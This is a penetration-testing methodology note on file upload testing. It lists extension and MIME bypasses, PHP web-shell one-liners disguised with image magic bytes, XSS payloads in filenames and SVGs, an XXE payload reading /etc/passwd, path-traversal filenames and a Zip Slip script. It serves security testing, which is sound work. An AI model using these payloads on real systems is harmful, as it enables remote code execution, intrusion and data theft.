---
title: "Phase 7 - File Upload Testing"
tags:
  - methodology
  - file-upload
  - xss
  - xxe
  - rce
  - bypass
phase: 7
created: 2026-05-27
status: active
---

# Phase 7 - File Upload Testing

## Purpose

File upload functionality is one of the most dangerous features in web applications. A misconfigured upload can lead to stored XSS, XXE, path traversal, or remote code execution. There is almost always a filter - your job is to understand and bypass it.

> **ZSeano's principle:** There is a 99% chance the developer has created a filter as to what files to allow and what to block. I know before I've even tested the feature there will be a filter in place. It's all about providing malformed input and seeing how much of that they trust.


## 7.1 Initial Recon on Upload Features

Before testing bypasses, understand the upload mechanism:

```
Questions to answer:
[ ] What file types are explicitly allowed? (jpg, png, gif, pdf?)
[ ] Where are uploaded files stored? (same domain, CDN, S3 bucket?)
[ ] Are files renamed on upload or is the original filename preserved?
[ ] Is the file accessible after upload? What URL?
[ ] Is the Content-Type trusted or is the actual file content checked?
[ ] Are files served with the correct Content-Type header?
[ ] Is there a file size limit?
```


## 7.2 Extension Filter Testing

Start with the least threatening files to understand how strict the filter is:

```bash
# Step 1: Test what's allowed
.txt    → if blocked, filter is strict
.svg    → often forgotten, allows XSS
.xml    → often forgotten, allows XXE
.html   → allows XSS if served on same domain
.pdf    → sometimes allows XXE

# Step 2: Test extension bypass techniques
file.php/.jpg           # Null-like path confusion
file.php%00.jpg         # Null byte (older PHP)
file.php%0a.jpg         # Newline character
file.php%0d%0a.jpg      # CRLF
file.html%0d%0a.jpg     # CRLF with HTML
file.pHp                # Case variation
file.php5               # Alternative PHP extension
file.phtml              # Alternative PHP extension
file.phar               # PHP archive
file.shtml              # Server-side includes
file.                   # Trailing dot (Windows)
file.php.               # Trailing dot
.php                    # No filename, just extension
file                    # No extension at all
```


## 7.3 Content-Type & Magic Bytes Bypass

```bash
# Change Content-Type to bypass MIME checks
# Original:
Content-Type: application/x-php

# Bypass:
Content-Type: image/jpeg
Content-Type: image/png
Content-Type: image/gif

# Add image magic bytes to a PHP file
# GIF magic bytes: GIF89a
echo -e 'GIF89a\n<?php system($_GET["cmd"]); ?>' > shell.php.gif

# PNG magic bytes
printf '\x89PNG\r\n\x1a\n<?php system($_GET["cmd"]); ?>' > shell.php

# JPEG magic bytes
printf '\xff\xd8\xff<?php system($_GET["cmd"]); ?>' > shell.php
```


## 7.4 Filename-Based XSS

If the filename is reflected anywhere on the page:

```bash
# XSS in filename
"><svg onload=alert(1)>.jpg
"><img src=x onerror=alert(1)>.png
<script>alert(1)</script>.jpg
58832_300x300.jpg<svg onload=confirm()>

# In the multipart form data:
Content-Disposition: form-data; name="file"; filename="test.jpg<svg onload=alert(1)>"
```


## 7.5 Content-Disposition Manipulation

```http
# Provide mismatched extension and Content-Type
------WebKitFormBoundary
Content-Disposition: form-data; name="imageupload"; filename="shell.jpg"
Content-Type: text/html

<html><script>alert(1)</script></html>

# No extension
Content-Disposition: form-data; name="imageupload"; filename="shell."
Content-Type: text/html

# Only extension, no name
Content-Disposition: form-data; name="imageupload"; filename=".html"
Content-Type: image/png

<html>HTML code!</html>

# No filename at all
Content-Disposition: form-data; name="imageupload"
Content-Type: text/html
```


## 7.6 SVG Upload for XSS

SVG files are XML-based and can contain JavaScript. Often overlooked by filters.

```xml
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg version="1.1" xmlns="http://www.w3.org/2000/svg">
  <script type="text/javascript">alert(document.domain)</script>
</svg>
```

```xml
<!-- Shorter version -->
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>
```


## 7.7 XXE via File Upload

```xml
<!-- SVG with XXE -->
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg">
  <text font-size="16" x="0" y="16">&xxe;</text>
</svg>

<!-- DOCX/XLSX/PPTX - these are ZIP files containing XML -->
# Unzip the file, modify the XML inside, rezip and upload
unzip document.docx -d docx_contents/
# Edit docx_contents/word/document.xml to add XXE payload
cd docx_contents && zip -r ../malicious.docx .
```


## 7.8 Path Traversal via Filename

```bash
# Try to write files outside the intended upload directory
filename="../../../var/www/html/shell.php"
filename="....//....//....//var/www/html/shell.php"
filename="%2e%2e%2f%2e%2e%2fshell.php"
filename="..%252f..%252fshell.php"
```


## 7.9 Zip Slip (Archive Extraction)

If the application extracts ZIP/TAR files:

```bash
# Create a malicious ZIP with path traversal in filename
# Using zip-slip tool or manually:
python3 -c "
import zipfile
with zipfile.ZipFile('evil.zip', 'w') as z:
    z.write('/etc/passwd', '../../../var/www/html/pwned.txt')
"
```


## 7.10 File Upload Checklist

```
[ ] Tested .txt, .svg, .xml, .html uploads
[ ] Tested extension bypass (null byte, case, double extension)
[ ] Tested Content-Type bypass (image/jpeg for PHP file)
[ ] Tested magic bytes bypass
[ ] Tested filename XSS (if filename is reflected)
[ ] Tested SVG upload for XSS
[ ] Tested SVG/DOCX/XLSX for XXE
[ ] Tested path traversal in filename
[ ] Checked where files are stored (same domain = higher impact)
[ ] Checked Content-Type of served files (text/html = XSS possible)
[ ] Tested ZIP/archive extraction for Zip Slip
[ ] Compared upload behavior between desktop and mobile app
[ ] Compared upload behavior between different upload features on same app
```

> **ZSeano's tip:** Just because uploading your profile photo on example.com wasn't vulnerable doesn't mean different code is used when uploading on developer.example.com. Test every upload feature independently.


## Decision Points

| Finding                                               | Next Action                                       |
| ----------------------------------------------------- | ------------------------------------------------- |
| SVG upload allowed                                    | Test for XSS and XXE                              |
| File served on same domain with original Content-Type | High-impact XSS possible                          |
| Filename reflected on page                            | Test for XSS in filename                          |
| Archive extraction present                            | Test for Zip Slip                                 |
| File stored on CDN subdomain                          | Check if CDN is in CSP - may still be exploitable |

→ Proceed to **[Phase 8 - API Testing](./08-api-testing.md)**
